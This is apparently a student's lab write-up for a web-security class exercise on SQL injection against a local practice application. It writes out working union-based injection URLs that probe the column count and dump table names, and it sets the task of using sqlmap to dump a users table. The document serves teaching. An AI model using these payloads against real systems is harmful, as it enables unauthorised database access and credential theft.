# Class Activity 9.1 SQLi Review

You were exposed to basic SQL Injection in SEC260 - Web and Application Security.  It is a very common method of exploitation and deserves some consideration and review in this class.

sudo php -S 127.0.0.1:8090 -t .


## Preparation

Mysqld configuration on Kali (it was already installed.

### Deliverables

1.  Display the Login name and password for arbitrary user

<img width="840" height="380" alt="image" src="https://github.com/user-attachments/assets/e611f2d3-5e49-4931-9eb0-8182e8a7a6bc" />

2.  Error condition when number of columns are exceeded

`http://127.0.0.1:8090/Less-1/?id=1%27%20union%20all%20select%201,2,3,4%20--+`
<img width="959" height="415" alt="image" src="https://github.com/user-attachments/assets/68f098f7-d2bb-49c6-a4fc-cc8a4e6e39f0" />

3.  A Union select that displays your own value for login name and password

<img width="968" height="488" alt="image" src="https://github.com/user-attachments/assets/1c464da1-cb21-4aac-84fe-4673b6792c0c" /> 

4.  Another union that displays the mysql user and database

<img width="1297" height="493" alt="image" src="https://github.com/user-attachments/assets/3a924eb1-1b30-472b-9ca7-297419de50df" />

5.  A union that dumps all the tables in the current database

<img width="812" height="34" alt="image" src="https://github.com/user-attachments/assets/550426be-8d0a-42fa-b725-1e23c931c3ee" />

`http://127.0.0.1:8090/Less-1/?id=-1%27%20union%20all%20select%201,GROUP_CONCAT(table_name),3%20from%20information_schema.tables--+`

<img width="960" height="445" alt="image" src="https://github.com/user-attachments/assets/f6efbbb4-014f-465b-8ea2-aa32e4b2eed7" />

6.  A union that dumps all the usernames and passwords

<img width="1933" height="440" alt="image" src="https://github.com/user-attachments/assets/a1c982de-7174-4218-87ee-ff79df31feda" />

Deliverable 7.  Figure out how to run sqlmap against the vulnerable uri:  http://127.0.0.1:8090/Less-1?id=1

1. Clone it into mysql folder 

`git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git sqlmap-dev`

https://sqlmap.org/

2. 
Run it in the same directory 

●    Run this using Medium Difficulty and Intermediate Enumeration.
●    Figure out how to dump the contents of the users table in the security database.
●    Provide a screenshot showing the results of dumping the user's table.